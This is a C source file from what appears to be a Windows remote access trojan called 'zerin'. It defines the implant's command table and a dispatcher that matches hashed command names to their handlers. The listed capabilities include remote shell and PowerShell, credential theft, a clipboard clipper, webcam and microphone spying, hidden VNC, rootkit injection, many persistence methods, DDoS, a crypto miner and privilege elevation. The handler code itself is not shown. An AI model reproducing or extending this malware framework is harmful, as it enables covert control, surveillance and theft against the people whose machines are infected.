#include "zerin.h"
#include "cmd_hashes_gen.h"
#include <string.h>
#include <stdlib.h>

typedef struct {
    uint32_t            hash;
    command_handler_fn  handler;
} command_entry_t;

static const command_entry_t command_table[] = {
    { CMD_HASH_SHELL,               cmd_shell          },
    { CMD_HASH_WHOAMI,              cmd_whoami         },
    { CMD_HASH_PS,                  cmd_ps             },
    { CMD_HASH_LS,                  cmd_ls             },
    { CMD_HASH_CD,                  cmd_cd             },
    { CMD_HASH_PWD,                 cmd_pwd            },
    { CMD_HASH_UPLOAD,              cmd_upload         },
    { CMD_HASH_DOWNLOAD,            cmd_download       },
    { CMD_HASH_SCREENSHOT,          cmd_screenshot     },
    { CMD_HASH_NETSTAT,             cmd_netstat        },
    { CMD_HASH_IFCONFIG,            cmd_ifconfig       },
    { CMD_HASH_REG_READ,            cmd_reg_read       },
    { CMD_HASH_REG_WRITE,           cmd_reg_write      },
    { CMD_HASH_PERSIST_RUNKEY,      cmd_persist_runkey },
    { CMD_HASH_PERSIST_SCHTASK,     cmd_persist_schtask },
    { CMD_HASH_PERSIST_SERVICE,     cmd_persist_service },
    { CMD_HASH_ENV,                 cmd_env            },
    { CMD_HASH_SYSINFO,            cmd_sysinfo        },
    { CMD_HASH_PERSIST_STARTUP,     cmd_persist_startup     },
    { CMD_HASH_PERSIST_LOGONSCRIPT, cmd_persist_logonscript },
    { CMD_HASH_PERSIST_SCREENSAVER, cmd_persist_screensaver },
    { CMD_HASH_PERSIST_IFEO,        cmd_persist_ifeo        },
    { CMD_HASH_PERSIST_BITS,        cmd_persist_bits        },
    { CMD_HASH_PERSIST_COM,         cmd_persist_com         },
    { CMD_HASH_PERSIST_DLLHIJACK,   cmd_persist_dllhijack   },
    { CMD_HASH_PERSIST_WMI,         cmd_persist_wmi         },
    { CMD_HASH_PERSIST_PORTMON,     cmd_persist_portmon     },
    { CMD_HASH_PERSIST_SSP,         cmd_persist_ssp         },
    { CMD_HASH_DELETE,              cmd_delete              },
    { CMD_HASH_ENCRYPT,             cmd_encrypt             },
    { CMD_HASH_DECRYPT,             cmd_decrypt             },
    { CMD_HASH_EXECUTE,             cmd_execute             },
    { CMD_HASH_UNINSTALL,           cmd_uninstall           },
    { CMD_HASH_RESTART,             cmd_restart             },
    { CMD_HASH_SHUTDOWN,            cmd_shutdown            },
    { CMD_HASH_TROLL_MSGBOX,        cmd_troll_msgbox        },
    { CMD_HASH_TROLL_TTS,           cmd_troll_tts           },
    { CMD_HASH_TROLL_WEBSITE,       cmd_troll_website       },
    { CMD_HASH_TROLL_WALLPAPER,     cmd_troll_wallpaper     },
    { CMD_HASH_TROLL_TASKBAR,       cmd_troll_taskbar       },
    { CMD_HASH_TROLL_CD_TRAY,       cmd_troll_cd_tray       },
    { CMD_HASH_CHAT,                cmd_chat                },
    { CMD_HASH_ROOTKIT_STATUS,      cmd_rootkit_status      },
    { CMD_HASH_ROOTKIT_INJECT,      cmd_rootkit_inject      },
    { CMD_HASH_ROOTKIT_INJECT_ALL,  cmd_rootkit_inject_all  },
    { CMD_HASH_VNC_START,           cmd_vnc_start           },
    { CMD_HASH_VNC_STOP,            cmd_vnc_stop            },
    { CMD_HASH_HVNC_START,          cmd_hvnc_start          },
    { CMD_HASH_HVNC_STOP,           cmd_hvnc_stop           },
    { CMD_HASH_HVNC_EXEC,           cmd_hvnc_exec           },
    { CMD_HASH_POWERSHELL,          cmd_powershell          },
    { CMD_HASH_KILL,                cmd_kill                },
    { CMD_HASH_WINDOWS,             cmd_windows             },
    { CMD_HASH_INSTALLED_APPS,      cmd_installed_apps      },
    { CMD_HASH_SPECS,               cmd_specs               },
    { CMD_HASH_TROLL_SWAPMOUSE,     cmd_troll_swapmouse     },
    { CMD_HASH_TROLL_DISABLESOUND,  cmd_troll_disablesound  },
    { CMD_HASH_TROLL_BLACKSCREEN,   cmd_troll_blackscreen   },
    { CMD_HASH_TROLL_DISABLEKEYBOARD, cmd_troll_disablekeyboard },
    { CMD_HASH_TROLL_DISABLEMOUSE,  cmd_troll_disablemouse  },
    { CMD_HASH_TROLL_REROUTESITES,  cmd_troll_reroutesites  },
    { CMD_HASH_CREDS,               cmd_creds              },
    { CMD_HASH_CLIPPER_START,       cmd_clipper_start      },
    { CMD_HASH_CLIPPER_STOP,        cmd_clipper_stop       },
    { CMD_HASH_CLIPPER_CONFIG,      cmd_clipper_config     },
    { CMD_HASH_WEBCAM_START,        cmd_webcam_start       },
    { CMD_HASH_WEBCAM_STOP,         cmd_webcam_stop        },
    { CMD_HASH_WEBCAM_LIST,         cmd_webcam_list        },
    { CMD_HASH_MIC_START,           cmd_mic_start          },
    { CMD_HASH_MIC_STOP,            cmd_mic_stop           },
    { CMD_HASH_SOCKS5_START,        cmd_socks5_start       },
    { CMD_HASH_SOCKS5_STOP,         cmd_socks5_stop        },
    { CMD_HASH_DDOS_START,          cmd_ddos_start         },
    { CMD_HASH_DDOS_STOP,           cmd_ddos_stop          },
    { CMD_HASH_MINER_START,         cmd_miner_start        },
    { CMD_HASH_MINER_STOP,          cmd_miner_stop         },
    { CMD_HASH_MINER_STATUS,        cmd_miner_status       },
    { CMD_HASH_ELEVATE,             cmd_elevate            },
    { 0, NULL }
};

int command_dispatch(const task_t *task, task_result_t *result, char *cwd) {
    memset(result, 0, sizeof(*result));
    strncpy(result->task_id, task->task_id, 36);
    result->task_id[36] = '\0';

    uint32_t h = fnv1a_hash(task->command);
    for (const command_entry_t *entry = command_table; entry->handler != NULL; entry++) {
        if (entry->hash == h) {
            return entry->handler(task, result, cwd);
        }
    }

    // Unknown command
    result->success = false;
    result->error_code = -1;
    result->error_message = _strdup("Unknown command");
    return -1;
}
